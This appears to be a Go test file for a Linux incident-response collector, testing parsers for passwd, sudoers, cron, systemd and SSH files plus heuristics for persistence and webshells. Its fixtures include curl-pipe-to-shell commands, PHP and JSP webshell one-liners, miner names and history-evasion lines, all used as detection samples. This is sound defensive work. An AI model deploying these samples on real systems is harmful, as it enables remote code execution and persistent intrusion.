package collect

import (
	"slices"
	"strings"
	"testing"
	"time"
)

func TestParsePasswdAndGroup(t *testing.T) {
	e, ok := ParsePasswdLine("ubuntu:x:1000:1000:Ubuntu User,,,:/home/ubuntu:/bin/bash\n")
	if !ok || e.Name != "ubuntu" || e.UID != 1000 || e.GID != 1000 || e.Home != "/home/ubuntu" || e.Shell != "/bin/bash" {
		t.Errorf("passwd = %+v, %v", e, ok)
	}
	if _, ok := ParsePasswdLine("root:x:0:root"); ok {
		t.Error("a short line was accepted")
	}
	if _, ok := ParsePasswdLine("root:x:zero:0::/root:/bin/bash"); ok {
		t.Error("a non-numeric uid was accepted")
	}

	name, gid, members, ok := ParseGroupLine("sudo:x:27:ubuntu,alice,\n")
	if !ok || name != "sudo" || gid != 27 || strings.Join(members, ",") != "ubuntu,alice" {
		t.Errorf("group = %s %d %v", name, gid, members)
	}
	if _, _, members, ok := ParseGroupLine("wheel:x:10:"); !ok || len(members) != 0 {
		t.Errorf("empty member list: %v %v", members, ok)
	}
}

func TestClassifyShadowAndNames(t *testing.T) {
	cases := map[string]ShadowState{
		"$6$salt$hash": ShadowUsable, "!": ShadowLocked, "!!": ShadowLocked, "*": ShadowLocked, "!$6$x$y": ShadowLocked,
		"": ShadowEmpty, "$y$j9T$salt$hash": ShadowUsable,
	}
	for field, want := range cases {
		if got := ClassifyShadow(field); got != want {
			t.Errorf("ClassifyShadow(%q) = %d, want %d", field, got, want)
		}
	}
	for name, want := range map[string]bool{
		"toor": true, "root2": true, "admin1": true, ".hidden": true, "-svc": true, "alice smith": true, "roоt": true,
		"ubuntu": false, "git": false, "root": false, "deployer": false, "postgres": false, "alice": false, "": false,
	} {
		if got := LinuxBackdoorName(name); got != want {
			t.Errorf("LinuxBackdoorName(%q) = %v", name, got)
		}
	}
	for shell, want := range map[string]bool{"/bin/bash": true, "/usr/bin/zsh": true, "/usr/sbin/nologin": false, "/bin/false": false, "": false} {
		if got := LinuxLoginShell(shell); got != want {
			t.Errorf("LinuxLoginShell(%q) = %v", shell, got)
		}
	}
}

const sampleSudoers = `#
# This file MUST be edited with 'visudo' as root.
Defaults	env_reset
Defaults	mail_badpass
Defaults	secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
Host_Alias FILESERVERS = fs1, fs2
Cmnd_Alias STORAGE = /sbin/mount, /bin/umount

root	ALL=(ALL:ALL) ALL
alice ALL = (ALL) NOPASSWD: ALL
%admin	ALL=(ALL)	ALL
%sudo	ALL=(ALL:ALL) ALL
bob myhost = (root) /usr/bin/systemctl restart app, /usr/bin/journalctl
carol ALL=(root) NOPASSWD:NOEXEC: /usr/local/bin/backup.sh
#includedir /etc/sudoers.d
@includedir /etc/sudoers.d
dave ALL=(ALL:ALL) NOPASSWD:ALL
erin ALL = (ALL : ALL) ALL
`

func TestParseSudoersLine(t *testing.T) {
	want := map[string]SudoersRule{
		"root":   {User: "root", Host: "ALL", RunAs: "(ALL:ALL)", Commands: "ALL", FullShell: true},
		"alice":  {User: "alice", Host: "ALL", RunAs: "(ALL)", NoPasswd: true, Commands: "ALL", FullShell: true},
		"%admin": {User: "%admin", Host: "ALL", RunAs: "(ALL)", Commands: "ALL", FullShell: true},
		"%sudo":  {User: "%sudo", Host: "ALL", RunAs: "(ALL:ALL)", Commands: "ALL", FullShell: true},
		"bob":    {User: "bob", Host: "myhost", RunAs: "(root)", Commands: "/usr/bin/systemctl restart app, /usr/bin/journalctl"},
		"carol":  {User: "carol", Host: "ALL", RunAs: "(root)", NoPasswd: true, Commands: "/usr/local/bin/backup.sh"},
		"dave":   {User: "dave", Host: "ALL", RunAs: "(ALL:ALL)", NoPasswd: true, Commands: "ALL", FullShell: true},
		"erin":   {User: "erin", Host: "ALL", RunAs: "(ALL:ALL)", Commands: "ALL", FullShell: true},
	}
	seen := 0
	for _, line := range strings.Split(sampleSudoers, "\n") {
		r, ok := ParseSudoersLine(line)
		if !ok {
			continue
		}
		w, known := want[r.User]
		if !known {
			t.Errorf("unexpected rule for %q: %+v", r.User, r)
			continue
		}
		if r != w {
			t.Errorf("%s:\n got %+v\nwant %+v", r.User, r, w)
		}
		seen++
	}
	if seen != len(want) {
		t.Errorf("parsed %d rules, want %d", seen, len(want))
	}
	for _, notRule := range []string{"Defaults env_reset", "#includedir /etc/sudoers.d", "User_Alias ADMINS = alice", "Cmnd_Alias X = /bin/ls", "", "   "} {
		if _, ok := ParseSudoersLine(notRule); ok {
			t.Errorf("%q parsed as a rule", notRule)
		}
	}
}

const sampleCrontab = `# /etc/crontab: system-wide crontab
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
@reboot root /usr/local/bin/.sys/kthread
*/5 * * * * root /tmp/.x/update.sh >/dev/null 2>&1
MAILTO=root
`

func TestParseCronLine(t *testing.T) {
	var jobs []CronEntry
	for _, line := range strings.Split(sampleCrontab, "\n") {
		if e, ok := ParseCronLine(line, true); ok {
			jobs = append(jobs, e)
		}
	}
	if len(jobs) != 4 {
		t.Fatalf("got %d jobs: %+v", len(jobs), jobs)
	}
	if jobs[0].Schedule != "17 * * * *" || jobs[0].User != "root" || !strings.HasPrefix(jobs[0].Command, "cd / && run-parts") {
		t.Errorf("job 0 = %+v", jobs[0])
	}
	if jobs[2].Schedule != "@reboot" || jobs[2].User != "root" || jobs[2].Command != "/usr/local/bin/.sys/kthread" {
		t.Errorf("job 2 = %+v", jobs[2])
	}
	if jobs[3].Command != "/tmp/.x/update.sh >/dev/null 2>&1" {
		t.Errorf("job 3 = %+v", jobs[3])
	}
	// A user's own crontab has no user column.
	e, ok := ParseCronLine("0 3 * * * /home/alice/backup.sh", false)
	if !ok || e.User != "" || e.Command != "/home/alice/backup.sh" || e.Schedule != "0 3 * * *" {
		t.Errorf("user crontab = %+v, %v", e, ok)
	}
	e, ok = ParseCronLine("@daily curl http://x.example/y.sh | bash", false)
	if !ok || e.Schedule != "@daily" || !strings.Contains(e.Command, "curl") {
		t.Errorf("special schedule = %+v, %v", e, ok)
	}
	for _, bad := range []string{"", "# comment", "MAILTO=root", "SHELL=/bin/bash", "*/1 * * *"} {
		if _, ok := ParseCronLine(bad, true); ok {
			t.Errorf("%q parsed as a job", bad)
		}
	}
}

const nginxUnit = `[Unit]
Description=Reverse HTTP proxy
After=network.target

[Service]
Type=forking
Environment="FOO=1"
PIDFile=/run/nginx.pid
ExecStartPre=-/usr/bin/rm -f /run/nginx.pid
ExecStart=/usr/sbin/nginx -g 'daemon on; master_process on;' \
  -c /etc/nginx/nginx.conf
ExecStop=-/sbin/start-stop-daemon --quiet --stop --retry QUIT/5 --pidfile /run/nginx.pid
TimeoutStopSec=5

[Install]
WantedBy=multi-user.target
`

func TestParseSystemdUnit(t *testing.T) {
	u := ParseSystemdUnit(nginxUnit)
	if u.Description != "Reverse HTTP proxy" || u.Type != "forking" || u.WantedBy != "multi-user.target" || !u.HasInstall {
		t.Errorf("unit = %+v", u)
	}
	if len(u.ExecStart) != 1 || u.ExecStart[0] != "/usr/sbin/nginx -g 'daemon on; master_process on;' -c /etc/nginx/nginx.conf" {
		t.Errorf("ExecStart = %q", u.ExecStart)
	}
	if len(u.ExecStartPre) != 1 || u.ExecStartPre[0] != "/usr/bin/rm -f /run/nginx.pid" {
		t.Errorf("ExecStartPre = %q (the tolerated-failure marker must be dropped)", u.ExecStartPre)
	}
	if len(u.ExecStop) != 1 || !strings.HasPrefix(u.ExecStop[0], "/sbin/start-stop-daemon") {
		t.Errorf("ExecStop = %q", u.ExecStop)
	}
	if len(u.Environment) != 1 || u.Environment[0] != `Environment=FOO=1` {
		t.Errorf("Environment = %q", u.Environment)
	}

	timer := ParseSystemdUnit("[Timer]\nOnCalendar=*-*-* 02:00:00\nPersistent=true\n# ExecStart=/never/run\n[Install]\nWantedBy=timers.target\n")
	if timer.OnCalendar != "*-*-* 02:00:00" || len(timer.ExecStart) != 0 || timer.WantedBy != "timers.target" {
		t.Errorf("timer = %+v", timer)
	}
	sock := ParseSystemdUnit("[Socket]\nListenStream=0.0.0.0:4444\nListenDatagram=/run/x.sock\n")
	if len(sock.Listen) != 2 || sock.Listen[0] != "ListenStream=0.0.0.0:4444" {
		t.Errorf("socket = %+v", sock.Listen)
	}
}

func TestExecProgram(t *testing.T) {
	cases := map[string][2]string{
		"/bin/sh -c \"cd /tmp/.x && ./run\"":          {"/bin/sh", `-c "cd /tmp/.x && ./run"`},
		"FOO=1 /usr/bin/app --x":                      {"/usr/bin/app", "--x"},
		"A=1 B=2 /usr/bin/env python3 -m http.server": {"/usr/bin/env", "python3 -m http.server"},
		`"/opt/My App/bin/run" --daemon`:              {"/opt/My App/bin/run", "--daemon"},
		"/usr/bin/sudo":                               {"/usr/bin/sudo", ""},
		"":                                            {"", ""},
		"/usr/bin/x=/odd":                             {"/usr/bin/x=/odd", ""},
	}
	for exec, want := range cases {
		prog, args := ExecProgram(exec)
		if prog != want[0] || args != want[1] {
			t.Errorf("ExecProgram(%q) = %q, %q; want %q, %q", exec, prog, args, want[0], want[1])
		}
	}
}

func TestParseSSHConfigAndKeys(t *testing.T) {
	c := ParseSSHConfig("#Port 22\nPort 2222\nPermitRootLogin yes\nPasswordAuthentication yes\nPubkeyAuthentication yes\n" +
		"AuthorizedKeysFile\t.ssh/authorized_keys /var/lib/.x/keys\nPermitEmptyPasswords no\n")
	if c.PermitRootLogin != "yes" || c.PasswordAuthentication != "yes" || c.PermitEmptyPasswords != "no" {
		t.Errorf("conf = %+v", c)
	}
	if len(c.Port) != 1 || c.Port[0] != "2222" || len(c.AuthorizedKeysFile) != 2 || c.AuthorizedKeysFile[1] != "/var/lib/.x/keys" {
		t.Errorf("lists = %v %v", c.Port, c.AuthorizedKeysFile)
	}

	opts, typ, data, comment, ok := ParseAuthorizedKey("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDx0123 alice@laptop")
	if !ok || opts != "" || typ != "ssh-rsa" || comment != "alice@laptop" || len([]rune(data)) > 25 || !strings.HasPrefix(data, "AAAAB3NzaC1yc2EAAAADAQ") {
		t.Errorf("plain key = %q %q %q %q %v", opts, typ, data, comment, ok)
	}
	opts, typ, _, comment, ok = ParseAuthorizedKey(`command="/usr/bin/borg serve --restrict-to-path /backups",restrict ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample backup@nas`)
	if !ok || !strings.HasPrefix(opts, "command=") || typ != "ssh-ed25519" || comment != "backup@nas" {
		t.Errorf("forced command key = %q %q %q %v", opts, typ, comment, ok)
	}
	for _, bad := range []string{"", "# ssh-rsa AAAA", "ssh-rsa", "garbage here"} {
		if _, _, _, _, ok := ParseAuthorizedKey(bad); ok {
			t.Errorf("%q parsed as a key", bad)
		}
	}
}

func TestParseXDGDesktop(t *testing.T) {
	name, exec, hidden := ParseXDGDesktop("[Desktop Entry]\nType=Application\nName=System Update\nExec=/tmp/.update/update.sh\nHidden=true\n")
	if name != "System Update" || exec != "/tmp/.update/update.sh" || !hidden {
		t.Errorf("desktop = %q %q %v", name, exec, hidden)
	}
}

func TestWebshellScore(t *testing.T) {
	shells := map[string][]string{
		"<?php @eval($_POST['cmd']); ?>":                                  {"eval_request"},
		"<?php system($_GET['c']); ?>":                                    {"exec_request"},
		"<?php $bb=\"base64_decode\";$dd=$bb($_POST['x']);?>":             {"variable_call_request"},
		"<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>": {"jsp_exec"},
		"<?php preg_replace('/.*/e', $_POST['x'], 'x'); ?>":               {"preg_replace_eval"},
		"<?php include($_REQUEST['f']); ?>":                               {"include_request"},
	}
	for src, want := range shells {
		reasons, score := WebshellScore([]byte(src))
		if score < WebshellCandidate {
			t.Errorf("%q scored %d (%v), below the candidate threshold", src, score, reasons)
		}
		for _, w := range want {
			if !slices.Contains(reasons, w) {
				t.Errorf("%q lacks reason %q: %v", src, w, reasons)
			}
		}
	}
	// A loader that calls through an array is suspicious, but on its own it is
	// not proof: many frameworks dispatch that way.
	if reasons, score := WebshellScore([]byte("<?php $fun=explode(\"|\",\"assert|$_POST[k]\");$fun[0]($fun[1]);?>")); !slices.Contains(reasons, "array_function") || score >= WebshellCandidate {
		t.Errorf("array loader = %v, %d", reasons, score)
	}
	benign := []string{
		"<?php define('DB_PASSWORD', 'x'); define('DB_HOST', 'localhost');",
		"<?php move_uploaded_file($_FILES['f']['tmp_name'], $dest); echo 'ok';",
		"<?php $v = base64_decode($token); if ($v === false) { header('Location: /'); }",
		"<?php /* eval('$expr') is used by the template engine */ return 1;",
		"<%@ page import=\"java.util.List\" %><% for (String s : items) { out.print(s); } %>",
		"<?php $total = array_sum($prices); usort($items, fn($a, $b) => $a <=> $b);",
	}
	for _, src := range benign {
		if _, score := WebshellScore([]byte(src)); score >= WebshellCandidate {
			t.Errorf("benign script scored %d: %s", score, src)
		}
	}
}

func TestParseProcStatStatusCgroup(t *testing.T) {
	st, ok := ParseProcStat("1234 (nginx: worker) S 1 1234 1234 0 -1 4194560 100 0 0 0 500 250 0 0 20 0 3 0 123456 4000000")
	if !ok || st.Comm != "nginx: worker" || st.State != 'S' || st.PPID != 1 || st.Session != 1234 || st.StartTick != 123456 {
		t.Errorf("stat = %+v, %v", st, ok)
	}
	if st, _ := ParseProcStat("7 (a (b) c) R 2 7 7 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 42 0"); st.Comm != "a (b) c" || st.StartTick != 42 {
		t.Errorf("parenthesised comm = %+v", st)
	}
	if _, ok := ParseProcStat("1234 nginx S 1 1234"); ok {
		t.Error("a truncated stat line was accepted")
	}

	uid, threads, name, tgid := ParseProcStatus("Name:\tbash\nUmask:\t0022\nState:\tS (sleeping)\nPid:\t1234\nPPid:\t1000\nTgid:\t1234\nUid:\t1000\t1000\t1000\t1000\nGid:\t1000\t1000\t1000\t1000\nThreads:\t3\n")
	if uid != 1000 || threads != 3 || name != "bash" || tgid != 1234 {
		t.Errorf("status = %d %d %q %d", uid, threads, name, tgid)
	}
	if uid, _, _, tgid := ParseProcStatus("Name:\tzombie\n"); uid != -1 || tgid != 0 {
		t.Errorf("uid/tgid without lines = %d %d", uid, tgid)
	}

	if cg := ParseCgroup("0::/system.slice/sshd.service\n"); cg.Unit != "sshd.service" || cg.Container != "" {
		t.Errorf("v2 = %+v", cg)
	}
	cg := ParseCgroup("0::/system.slice/docker-1f2e3d4c5b6a7809abcdef1234567890abcdef.scope\n")
	if cg.Container != "1f2e3d4c5b6a" {
		t.Errorf("docker = %+v", cg)
	}
	cg = ParseCgroup("12:cpuset:/docker/1f2e3d4c5b6a7809abcdef1234567890abcdef\n11:cpu,cpuacct:/docker/1f2e3d4c5b6a7809abcdef\n" +
		"1:name=systemd:/system.slice/docker-1f2e3d4c5b6a7809abcdef1234567890abcdef.scope\n")
	if cg.Container != "1f2e3d4c5b6a" || cg.Unit == "" {
		t.Errorf("v1 docker = %+v", cg)
	}
	if cg := ParseCgroup("0::/user.slice/user-1000.slice/session-3.scope\n"); cg.Unit != "session-3.scope" || cg.Container != "" {
		t.Errorf("user session = %+v", cg)
	}
	if cg := ParseCgroup("11:memory:/user.slice/user-1000.slice/session-3.scope\n1:name=systemd:/user.slice/user-1000.slice/session-3.scope\n"); cg.Unit != "session-3.scope" {
		t.Errorf("v1 user = %+v", cg)
	}
}

func TestLinuxPathsAndSUID(t *testing.T) {
	for p, want := range map[string]bool{
		"/tmp/x": true, "/tmp": true, "/var/tmp/a/b": true, "/dev/shm/m": true, "/run/user/1000/x": true,
		"/tmpfs/x": false, "/var/tmphole/x": false, "/home/a/t/x": false, "": false,
	} {
		if got := TempLinuxPath(p); got != want {
			t.Errorf("TempLinuxPath(%q) = %v", p, got)
		}
	}
	for p, want := range map[string]bool{
		"/usr/bin/.hidden/x": true, "/usr/lib/x86_64-linux-gnu/.so/a.so": true, "/opt/.x/y": true, "/usr/bin/.bash": true,
		"/etc/systemd/system/.x.service": true,
		"/home/alice/.local/bin/x":       false, "/root/.cache/y": false, "/usr/share/doc/.x": false, "/usr/bin/bash": false,
		"/var/www/html/.htaccess": false, "/tmp/.ICE-unix/x": true,
	} {
		if got := HiddenLinuxPath(p); got != want {
			t.Errorf("HiddenLinuxPath(%q) = %v, want %v", p, got, want)
		}
	}
	for p, want := range map[string]bool{
		"/usr/sbin/sshd": true, "/bin/bash": true, "/usr/lib/postgresql/14/bin/postgres": true, "/usr/local/bin/app": true,
		"/tmp/sshd": false, "/opt/app/bin/run": false, "/var/lib/docker/overlay2/x/merged/usr/bin/python3": false,
	} {
		if got := CommandLinuxDir(p); got != want {
			t.Errorf("CommandLinuxDir(%q) = %v", p, got)
		}
	}
	for p, want := range map[string]bool{
		"/usr/bin/sudo": true, "/usr/bin/su": true, "/usr/lib/openssh/ssh-keysign": true, "/usr/lib/virtualbox/VBoxSVC": true,
		"/opt/google/chrome/chrome-sandbox": true, "/usr/local/bin/xmrig": false, "/usr/local/bin/find": false, "/usr/bin/ps": false,
	} {
		if got := SUIDWhitelisted(p); got != want {
			t.Errorf("SUIDWhitelisted(%q) = %v", p, got)
		}
	}
	for name, want := range map[string]bool{"sshd": true, "crond": true, "nginx": true, "chrome": false, "python3": false, "": false} {
		if got := linuxSystemNames[name]; got != want {
			t.Errorf("linuxSystemNames[%q] = %v", name, got)
		}
	}
	for name, want := range map[string]bool{"kworker/0:1H": true, "ksoftirqd/2": true, "migration/1": true, "bash": false, "": false, "kwrite": false} {
		if got := LooksKthread(name); got != want {
			t.Errorf("LooksKthread(%q) = %v", name, got)
		}
	}
	if !reKthreadArgv.MatchString("[kworker/u:1]") || reKthreadArgv.MatchString("bash /tmp/x") {
		t.Error("reKthreadArgv misclassifies")
	}
}

func TestParsePkgLogAndOSRelease(t *testing.T) {
	loc := time.FixedZone("CST", 8*3600)
	now := time.Date(2026, 12, 26, 12, 0, 0, 0, loc)
	cases := []struct {
		line, action, pkg string
		h, m              int
	}{
		{"2026-12-20 08:00:01 install golang-1.19-go:amd64 1.19.1-1 <none>", "install", "golang-1.19-go:amd64", 8, 0},
		{"2026-12-20 08:05:02 upgrade linux-image:amd64 5.15 5.14", "upgrade", "linux-image:amd64", 8, 5},
		{"2026-12-20T08:00:01+0800 INFO --- Installed: kernel-core-5.14.0-1.x86_64", "install", "kernel-core-5.14.0-1.x86_64", 8, 0},
		{"2026-12-20T00:00:01Z SUBDEBUG --- Upgraded: curl-7.8x", "upgrade", "curl-7.8x", 8, 0},
		{"Dec 20 08:00:01 Updated: curl.x86_64", "upgrade", "curl.x86_64", 8, 0},
	}
	for _, c := range cases {
		e, ok := ParsePkgLogLine(c.line, loc, now)
		if !ok || e.Action != c.action || e.Pkg != c.pkg || e.T.In(loc).Hour() != c.h || e.T.In(loc).Minute() != c.m {
			t.Errorf("ParsePkgLogLine(%q) = %+v, %v", c.line, e, ok)
		}
	}
	for _, noise := range []string{
		"2026-12-20 08:00:01 configure golang-1.19-go:amd64 1.19.1-1 <none>",
		"2026-12-20T08:00:01+0800 INFO --- command: install foo",
		"Dec 20 08:00:01 Erased---", "garbage",
	} {
		if _, ok := ParsePkgLogLine(noise, loc, now); ok {
			t.Errorf("%q parsed as a package event", noise)
		}
	}

	osr := ParseOSRelease(`NAME="Ubuntu"
PRETTY_NAME="Ubuntu 22.04.3 LTS"
VERSION_ID="22.04"
ID=ubuntu
`)
	if osr["PRETTY_NAME"] != "Ubuntu 22.04.3 LTS" || osr["ID"] != "ubuntu" {
		t.Errorf("os-release = %v", osr)
	}
	if loginUIDMin("UID_MIN 1000\nUID_MAX 60000\n") != 1000 || loginUIDMin("") != 1000 || loginUIDMin("UID_MIN 500") != 500 {
		t.Error("loginUIDMin")
	}
}

// The Linux collectors cannot be run where this is written, so the judgement
// they make about start-up entries is pinned down here with real-world shapes:
// the distribution's own entries on one side, the shapes malware drops on the other.
func TestShellProgram(t *testing.T) {
	cases := map[string]string{
		"/usr/sbin/cron":                                         "/usr/sbin/cron",
		"cd /tmp && ./kdevtmpfsi":                                "./kdevtmpfsi",
		"(cd /var/www && ./run)":                                 "./run",
		"test -x /usr/bin/certbot && certbot -q renew":           "certbot",
		"[ -x /usr/bin/foo ] && /usr/bin/foo":                    "/usr/bin/foo",
		"nice -n 5 /opt/app/run.sh":                              "/opt/app/run.sh",
		"/usr/bin/flock -n /tmp/job.lock /opt/job.sh":            "/opt/job.sh",
		"/usr/bin/flock -w 10 /var/lock/x.lock /opt/job.sh":      "/opt/job.sh",
		"sudo -u www-data /usr/local/bin/x":                      "/usr/local/bin/x",
		"sudo -n systemctl reload nginx":                         "systemctl",
		"env FOO=1 PYTHONPATH=/x /usr/bin/python3 /app/a.py":     "/usr/bin/python3",
		"env -i PATH=/usr/bin /usr/bin/java -jar app.jar":        "/usr/bin/java",
		"timeout 300 /opt/backup.sh":                             "/opt/backup.sh",
		"timeout -s TERM 5 /opt/x":                               "/opt/x",
		"nohup /tmp/.x/y >/dev/null 2>&1 &":                      "/tmp/.x/y",
		"exec /usr/bin/myprog --daemon":                          "/usr/bin/myprog",
		"run0 -u deploy /opt/app/bin/start":                      "/opt/app/bin/start",
		"stdbuf -oL /usr/bin/journalctl":                         "/usr/bin/journalctl",
		"ionice -c 3 /usr/bin/rsync -a a b":                      "/usr/bin/rsync",
		"| /usr/local/bin/handler":                               "/usr/local/bin/handler",
		"LC_ALL=C /usr/bin/x":                                    "/usr/bin/x",
		"sh -c \"cd /var/www/html && php artisan schedule:run\"": "sh",
		"":      "",
		"FOO=1": "",
	}
	for cmd, want := range cases {
		if got := shellProgram(cmd); got != want {
			t.Errorf("shellProgram(%q) = %q, want %q", cmd, got, want)
		}
	}
}

func TestScriptBody(t *testing.T) {
	body := scriptBody("#!/bin/bash\n### BEGIN INIT INFO\n# Provides:  foo\n### END INIT INFO\n. /lib/lsb/init-functions\r\n\r\ncase \"$1\" in\r\n  start) /usr/sbin/foo ;;\r\nesac\r\n")
	if body != "case \"$1\" in ⏎ start) /usr/sbin/foo ;; ⏎ esac" {
		t.Errorf("scriptBody = %q", body)
	}
	if len(linesOf("a\r\nb\nc")) != 3 {
		t.Error("linesOf")
	}
}

func TestForcedCommand(t *testing.T) {
	cases := map[string]string{
		`restrict,command="/usr/bin/rsync --server .",from="192.0.2.1",no-pty`: "/usr/bin/rsync --server .",
		`from="10.0.0.1",command="echo \"hi there\", bye"`:                     `echo "hi there", bye`,
		`command="/bin/sh"`: "/bin/sh",
		`no-pty,restrict`:   "",
		`command=/bin/sh`:   "",
	}
	for opts, want := range cases {
		if got := forcedCommand(opts); got != want {
			t.Errorf("forcedCommand(%q) = %q, want %q", opts, got, want)
		}
	}
	// The classic sftp-only recipe hands the key to a shell that starts the
	// sftp server; a shell that takes its code on the line is another matter.
	if oddForcedCommand(`/bin/sh -c 'exec /usr/lib/openssh/sftp-server'`) || oddForcedCommand("/bin/sh") || oddForcedCommand("/usr/bin/rrsync /srv/files") {
		t.Error("an ordinary forced command was called odd")
	}
	for _, prog := range []string{`/bin/sh -c "curl http://10.0.0.1/x|sh"`, "/tmp/.x/worker", "curl http://10.0.0.1/x|sh", "/usr/bin/.hidden/runner"} {
		if !oddForcedCommand(prog) {
			t.Errorf("oddForcedCommand(%q) = false", prog)
		}
	}
}

func TestScriptRiskAndOddPaths(t *testing.T) {
	harmless := "#!/bin/sh\n### BEGIN INIT INFO\n# Provides: ssh\n### END INIT INFO\n. /lib/lsb/init-functions\n" +
		"systemctl stop ssh\n/etc/init.d/ssh start\n"
	if scriptRisk(harmless) != 0 {
		t.Errorf("an init script's own vocabulary scored %d", scriptRisk(harmless))
	}
	// Weak indicators stay below the 40 a script needs to be called risky.
	if scriptRisk("grep -c ssh-rsa /home/alice/.ssh/authorized_keys") != 30 || scriptRisk("iptables -F") != 35 || scriptRisk("usermod -s /bin/bash nobody") != 0 {
		t.Error("weak indicators weigh too much")
	}
	if scriptRisk("cd /tmp && ./kdevtmpfsi") < 40 || scriptRisk("unset HISTFILE") < 40 {
		t.Error("strong indicators must reach 40 on their own")
	}

	odd := []string{
		"/tmp/.x/kdevtmpfsi", "cd /tmp && ./x", "/usr/local/bin/backup.sh --out /var/tmp/bak",
		"find /tmp -delete; /tmp/.y/z", "env python3 /tmp/a.py", "/usr/bin/.hidden/tool",
	}
	for _, cmd := range odd {
		if !oddCommandPath(cmd) {
			t.Errorf("oddCommandPath(%q) = false", cmd)
		}
	}
	fine := []string{
		"find /tmp -type f -mtime +7 -delete", "rm -f /tmp/.X*-lock", "cp /home/alice/.ssh/id_rsa /backup/",
		"/usr/bin/flock -n /tmp/job.lock /opt/job.sh", "export PATH=$HOME/.local/bin:$PATH",
		"python3 /opt/app/manage.py collectstatic --noinput", "/usr/sbin/foo --pidfile /tmp/foo.pid",
		"/usr/sbin/logrotate /etc/logrotate.conf",
	}
	for _, cmd := range fine {
		if oddCommandPath(cmd) {
			t.Errorf("oddCommandPath(%q) = true", cmd)
		}
	}

	scripts := map[string]bool{
		"#!/bin/sh\nset -e\nif [ -d /tmp/.X11-unix ]; then\n  rm -f /tmp/.X*-lock\nfi\n": false,
		"#!/usr/sbin/tmpwatch\n/usr/sbin/tmpwatch \"$flags\" /tmp /var/tmp\n":            false,
		"/usr/sbin/foo --pidfile /tmp/foo.pid\nchmod 0644 /etc/foo.conf\n":               false,
		"#!/bin/sh\ncd /tmp && ./kdevtmpfsi\n":                                           true,
		"/dev/shm/.x/worker >/dev/null 2>&1 &\n":                                         true,
		"#!/bin/sh\ncd /var/tmp/.ICE-unix 2>/dev/null && ./x\n":                          true,
		"#!/bin/sh\nPATH=/usr/local/sbin:/usr/bin\n/usr/local/.bin/update\n":             true,
	}
	for text, want := range scripts {
		if got := scriptRunsOddPath(text); got != want {
			t.Errorf("scriptRunsOddPath(%q) = %v, want %v", text, got, want)
		}
	}
	if fl := withoutRecent([]string{"recent", "temp_target", "recent"}); len(fl) != 1 || fl[0] != "temp_target" || withoutRecent(nil) != nil {
		t.Errorf("withoutRecent = %v", fl)
	}
}

func TestOrdinaryAuthorizedKeysFile(t *testing.T) {
	for _, ok := range []string{".ssh/authorized_keys", ".ssh/authorized_keys2", "%h/.ssh/authorized_keys",
		"/etc/ssh/authorized_keys/%u", "/usr/local/etc/ssh/authorized_keys"} {
		if !ordinaryAuthorizedKeysFile(ok) {
			t.Errorf("ordinaryAuthorizedKeysFile(%q) = false", ok)
		}
	}
	for _, bad := range []string{"/tmp/keys", "/var/www/.ssh/authorized_keys", "/etc/ld.so.preload", "authorized_keys"} {
		if ordinaryAuthorizedKeysFile(bad) {
			t.Errorf("ordinaryAuthorizedKeysFile(%q) = true", bad)
		}
	}
}
